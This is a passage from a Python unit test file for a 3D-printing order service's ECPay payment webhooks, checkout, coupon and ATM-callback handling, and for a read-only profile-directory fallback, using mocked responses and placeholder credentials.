                        "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                        "MerchantTradeNo": trade_no_2,
                        "RtnCode": "1",
                        "RtnMsg": "付款成功",
                        "TradeAmt": "10",
                        "TradeNo": "261116TAMPER",
                        "SimulatePaid": "0",
                    }
                )
                tamper_resp = client.post(
                    "/api/v1/commerce/webhook/ecpay",
                    content=tamper_payload,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(tamper_resp.status_code, 400)
                self.assertEqual(tamper_resp.text, "0|Amount Mismatch")
                self.assertEqual(orders_store.get(order_id)["status"], "pending_payment")

                # 6b. 當前嘗試 (trade_no_2) 刷卡失敗 -> 轉為 payment_failed，仍可 /repay 重新產生 trade_no_3
                fail_payload = self._build_webhook_payload(
                    {
                        "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                        "MerchantTradeNo": trade_no_2,
                        "RtnCode": "10100058",
                        "RtnMsg": "信用卡授權失敗",
                        "TradeAmt": "165",
                        "TradeNo": "261116FAIL02",
                        "SimulatePaid": "0",
                    }
                )
                fail_resp = client.post(
                    "/api/v1/commerce/webhook/ecpay",
                    content=fail_payload,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(fail_resp.status_code, 200)
                self.assertEqual(orders_store.get(order_id)["status"], "payment_failed")

                repay_3 = client.post(
                    f"/api/v1/commerce/orders/{order_id}/repay",
                    headers={"X-Order-Token": access_token, "X-CloudPrint-Client": "1"},
                )
                self.assertEqual(repay_3.status_code, 200)
                trade_no_3 = repay_3.json()["form_fields"]["MerchantTradeNo"]
                self.assertEqual(orders_store.get(order_id)["status"], "pending_payment")

                # 7. 正確金額實付通知 -> 升級為 queued，且重複通知保持冪等
                paid_payload = self._build_webhook_payload(
                    {
                        "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                        "MerchantTradeNo": trade_no_3,
                        "RtnCode": "1",
                        "RtnMsg": "付款成功",
                        "TradeAmt": "165",
                        "TradeNo": "261116OK9999",
                        "PaymentDate": "2026/11/16 03:00:00",
                        "SimulatePaid": "0",
                    }
                )
                paid_resp = client.post(
                    "/api/v1/commerce/webhook/ecpay",
                    content=paid_payload,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(paid_resp.status_code, 200)
                self.assertEqual(paid_resp.text, "1|OK")
                paid_order = orders_store.get(order_id)
                self.assertEqual(paid_order["status"], "queued")
                self.assertEqual(paid_order["payment_status"], "paid")
                self.assertEqual(paid_order["trade_no"], "261116OK9999")

                # 重複送出同筆已付款回呼 -> 保持冪等 queued
                dup_resp = client.post(
                    "/api/v1/commerce/webhook/ecpay",
                    content=paid_payload,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(dup_resp.status_code, 200)
                self.assertEqual(dup_resp.text, "1|OK")
                self.assertEqual(orders_store.get(order_id)["status"], "queued")

                # 已付款後不可再呼叫 /repay (409)
                repay_after_paid = client.post(
                    f"/api/v1/commerce/orders/{order_id}/repay",
                    headers={"X-Order-Token": access_token, "X-CloudPrint-Client": "1"},
                )
                self.assertEqual(repay_after_paid.status_code, 409)

                # 8. 管理員主動 QueryTradeInfo/V5 對帳 (/sync-payment)
                checkout_2 = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "gcode_filename": gcode_name,
                        "shipping_method": "cvs",
                        "customer_name": "王對帳",
                        "customer_phone": "0987654321",
                        "customer_email": "sync@example.com",
                        "shipping_store_name": "公館門市",
                        "shipping_store_id": "131387",
                    },
                ).json()
                order_2_id = checkout_2["order_id"]
                order_2_trade_no = checkout_2["form_fields"]["MerchantTradeNo"]

                unauth_sync = client.post(f"/api/v1/admin/orders/{order_2_id}/sync-payment")
                self.assertIn(unauth_sync.status_code, (401, 403))

                def _make_query_response(trade_status: str) -> mock.MagicMock:
                    resp = mock.MagicMock()
                    resp.status_code = 200
                    resp.text = self._build_webhook_payload(
                        {
                            "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                            "MerchantTradeNo": order_2_trade_no,
                            "TradeNo": "261116SYNC888",
                            "TradeAmt": "165",
                            "PaymentDate": "2026/11/16 03:05:00" if trade_status == "1" else "",
                            "PaymentType": "Credit_CreditCard",
                            "TradeStatus": trade_status,
                        }
                    ).decode("utf-8")
                    resp.raise_for_status = mock.MagicMock()
                    return resp

                auth_headers = {"Authorization": "Bearer test-admin-secret-token"}
                with mock.patch(
                    "app.commerce.providers.ecpay.httpx.AsyncClient.post",
                    new=mock.AsyncMock(return_value=_make_query_response("0")),
                ):
                    sync_pending = client.post(
                        f"/api/v1/admin/orders/{order_2_id}/sync-payment",
                        headers=auth_headers,
                    )
                self.assertEqual(sync_pending.status_code, 200)
                self.assertEqual(sync_pending.json()["status"], "pending_payment")

                with mock.patch(
                    "app.commerce.providers.ecpay.httpx.AsyncClient.post",
                    new=mock.AsyncMock(return_value=_make_query_response("1")),
                ):
                    sync_paid = client.post(
                        f"/api/v1/admin/orders/{order_2_id}/sync-payment",
                        headers=auth_headers,
                    )
                self.assertEqual(sync_paid.status_code, 200)
                self.assertEqual(sync_paid.json()["status"], "queued")
                self.assertEqual(orders_store.get(order_2_id)["payment_status"], "paid")

                # 9. 手機號碼後端必填驗證；同門號尚有待付款的同優惠碼訂單時不可再折抵
                coupon_body = {
                    "gcode_filename": gcode_name,
                    "shipping_store_id": "131386",
                    "coupon_code": "WELCOME20",
                }
                for bad_phone in ("", "12345", "0812345678"):
                    bad = client.post(
                        "/api/v1/commerce/checkout",
                        headers={"X-CloudPrint-Client": "1"},
                        json={**coupon_body, "customer_phone": bad_phone},
                    )
                    self.assertEqual(bad.status_code, 400, bad_phone)

                first = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={**coupon_body, "customer_phone": "0911-222-333"},
                )
                self.assertEqual(first.status_code, 200, first.text)
                self.assertEqual(first.json()["status"], "pending_payment")
                self.assertEqual(orders_store.get(first.json()["order_id"])["customer"]["phone"], "0911222333")

                stacked = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={**coupon_body, "customer_phone": "0911222333"},
                )
                self.assertEqual(stacked.status_code, 400)

                # 9a. 優惠碼總次數上限 (max_uses=1)：不同門號亦不可超額兌換；取消原訂單後自動釋放名額
                cfg_store.update(
                    {
                        "coupons": [
                            {"code": "WELCOME20", "discount": 20, "description": "限量首單", "enabled": True, "max_uses": 1},
                        ]
                    }
                )
                capped_validate = client.post(
                    "/api/v1/commerce/validate-coupon",
                    headers={"X-CloudPrint-Client": "1"},
                    json={"code": "WELCOME20"},
                )
                self.assertEqual(capped_validate.status_code, 200)
                self.assertFalse(capped_validate.json()["valid"])

                capped_checkout = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={**coupon_body, "customer_phone": "0911222555"},
                )
                self.assertEqual(capped_checkout.status_code, 400)

                orders_store.update(first.json()["order_id"], {"status": "cancelled"})
                released_validate = client.post(
                    "/api/v1/commerce/validate-coupon",
                    headers={"X-CloudPrint-Client": "1"},
                    json={"code": "WELCOME20"},
                )
                self.assertEqual(released_validate.status_code, 200)
                self.assertTrue(released_validate.json()["valid"])

                # 9a-2. 優惠碼可折抵整筆總額（含運費）：折至 1~5 元時綠界保底 6 元；折至 0 元則免跳轉直接入隊
                cfg_store.update(
                    {
                        "coupons": [
                            {"code": "NEARFREE", "discount": 164, "description": "幾乎免單", "enabled": True, "max_uses": 0},
                            {"code": "FREEALL", "discount": 200, "description": "全額免單", "enabled": True, "max_uses": 0},
                        ]
                    }
                )
                near_free = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "gcode_filename": gcode_name,
                        "shipping_store_id": "131386",
                        "customer_phone": "0911222666",
                        "coupon_code": "NEARFREE",
                    },
                )
                self.assertEqual(near_free.status_code, 200, near_free.text)
                self.assertEqual(near_free.json()["status"], "pending_payment")
                self.assertEqual(near_free.json()["pricing"]["total_price"], 6)
                self.assertEqual(near_free.json()["form_fields"]["TotalAmount"], "6")

                full_free = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "gcode_filename": gcode_name,
                        "shipping_store_id": "131386",
                        "customer_phone": "0911222777",
                        "coupon_code": "FREEALL",
                    },
                )
                self.assertEqual(full_free.status_code, 200, full_free.text)
                self.assertEqual(full_free.json()["status"], "queued")
                self.assertEqual(full_free.json()["provider"], "none")
                self.assertEqual(full_free.json()["pricing"]["total_price"], 0)
                self.assertEqual(full_free.json()["pricing"]["discount"], 165)

                # 9b. 缺少 7-11 門市店號應回 400
                no_store = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "gcode_filename": gcode_name,
                        "customer_phone": "0911222444",
                        "shipping_store_id": "",
                    },
                )
                self.assertEqual(no_store.status_code, 400)

                # 10. Credit_ATM 模式（含 Apple Pay 與 ATM 虛擬帳號）+ PaymentInfoURL 取號回呼 + 逾時後遲到付款自動恢復
                cfg_store.update({"commerce": {"ecpay_payment_methods": "Credit_ATM"}})
                atm_checkout = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "gcode_filename": gcode_name,
                        "shipping_method": "cvs",
                        "customer_name": "林學生",
                        "customer_phone": "0922333444",
                        "customer_email": "student@example.com",
                        "shipping_store_name": "師大門市",
                        "shipping_store_id": "131399",
                    },
                )
                self.assertEqual(atm_checkout.status_code, 200, atm_checkout.text)
                atm_body = atm_checkout.json()
                atm_fields = atm_body["form_fields"]
                self.assertEqual(atm_fields["ChoosePayment"], "ALL")
                self.assertEqual(atm_fields["IgnorePayment"], "WebATM#CVS#BARCODE")
                self.assertEqual(atm_fields["ExpireDate"], "3")
                self.assertEqual(atm_fields["PaymentInfoURL"], "https://api.example.com/api/v1/commerce/payment-info/ecpay")

                atm_order_id = atm_body["order_id"]
                atm_trade_no = atm_fields["MerchantTradeNo"]

                # 取號回呼驗章失敗 -> 400
                bad_info_resp = client.post(
                    "/api/v1/commerce/payment-info/ecpay",
                    content=b"MerchantID=3002607&MerchantTradeNo=" + atm_trade_no.encode() + b"&RtnCode=2&CheckMacValue=BAD",
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(bad_info_resp.status_code, 400)

                # 正確 ATM 取號回呼 (RtnCode=2) -> 儲存銀行代碼與虛擬帳號，仍保持 pending_payment
                atm_info_payload = self._build_webhook_payload(
                    {
                        "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                        "MerchantTradeNo": atm_trade_no,
                        "RtnCode": "2",
                        "RtnMsg": "Get VirtualAccount Succeeded",
                        "TradeNo": "261213ATM001",
                        "TradeAmt": "165",
                        "PaymentType": "ATM_FIRST",
                        "BankCode": "007",
                        "vAccount": "5219123456789012",
                        "ExpireDate": "2026/12/16",
                        "CustomField1": atm_order_id,
                    }
                )
                info_resp = client.post(
                    "/api/v1/commerce/payment-info/ecpay",
                    content=atm_info_payload,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(info_resp.status_code, 200, info_resp.text)
                self.assertEqual(info_resp.text, "1|OK")
                atm_stored = orders_store.get(atm_order_id)
                self.assertEqual(atm_stored["status"], "pending_payment")
                self.assertEqual(atm_stored["payment_info"]["kind"], "atm")
                self.assertEqual(atm_stored["payment_info"]["bank_code"], "007")
                self.assertEqual(atm_stored["payment_info"]["v_account"], "5219123456789012")
                self.assertEqual(atm_stored["payment_info"]["expire_date"], "2026/12/16")

                # 模擬逾時自動取消後仍收到 ATM 實付入帳 -> 自動恢復至 queued 防丟單
                orders_store.update(atm_order_id, {"status": "cancelled", "payment_status": "expired"})
                late_paid_payload = self._build_webhook_payload(
                    {
                        "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                        "MerchantTradeNo": atm_trade_no,
                        "RtnCode": "1",
                        "RtnMsg": "付款成功",
                        "TradeNo": "261213ATM001",
                        "TradeAmt": "165",
                        "PaymentType": "ATM_FIRST",
                        "SimulatePaid": "0",
                        "CustomField1": atm_order_id,
                    }
                )
                late_paid_resp = client.post(
                    "/api/v1/commerce/webhook/ecpay",
                    content=late_paid_payload,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(late_paid_resp.status_code, 200)
                self.assertEqual(orders_store.get(atm_order_id)["status"], "queued")
                self.assertEqual(orders_store.get(atm_order_id)["payment_status"], "paid")


class TestOrcaProfileSyncFallback(unittest.TestCase):
    """驗證共享 orca-slicer 在 CUSTOM_PROFILES_DIR 唯讀 (:ro) 時能退回寫入 SYNCED_PROFILES_DIR。"""

    def test_upload_and_delete_fallback_when_custom_dir_readonly(self) -> None:
        from orca import config as orca_config, main as orca_main, profiles as orca_profiles

        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_root = Path(tmpdir)
            ro_custom_dir = tmp_root / "ro_custom"
            synced_dir = tmp_root / "synced"
            ro_custom_dir.mkdir(parents=True, exist_ok=True)
            synced_dir.mkdir(parents=True, exist_ok=True)

            raw_3mf = _make_sample_3mf_bytes({"printable_height": "240"})
            orig_write_bytes = Path.write_bytes

            def _readonly_write_bytes(self_path: Path, data: bytes) -> int:
                if str(self_path).startswith(str(ro_custom_dir)):
                    raise OSError(30, "Read-only file system")
                return orig_write_bytes(self_path, data)

            with (
                mock.patch.object(orca_config.config, "api_key", "test-orca-key"),
                mock.patch.object(orca_config.config, "custom_profiles_dir", ro_custom_dir),
                mock.patch.object(orca_config.config, "synced_profiles_dir", synced_dir),
                mock.patch.object(orca_profiles, "profile_cache", {}),
                mock.patch.object(Path, "write_bytes", _readonly_write_bytes),
            ):
                client = TestClient(orca_main.app)
                headers = {"Authorization": "Bearer test-orca-key"}

                up_resp = client.post(
                    "/profiles",
                    headers=headers,
                    files={"file": ("FPGA.3mf", raw_3mf, "application/octet-stream")},
                    data={"profile_id": "FPGA"},
                )
                self.assertEqual(up_resp.status_code, 200, up_resp.text)
                self.assertEqual(up_resp.json()["synced"], "synced_dir")
                self.assertTrue((synced_dir / "FPGA.3mf").is_file())

                prof = orca_profiles.load_3mf_profile("FPGA")
                self.assertEqual(prof["profile_id"], "FPGA")

                del_resp = client.delete("/profiles/FPGA", headers=headers)
                self.assertEqual(del_resp.status_code, 200, del_resp.text)
                self.assertTrue(del_resp.json()["deleted"])
                self.assertFalse((synced_dir / "FPGA.3mf").exists())


if __name__ == "__main__":
    unittest.main(verbosity=2)

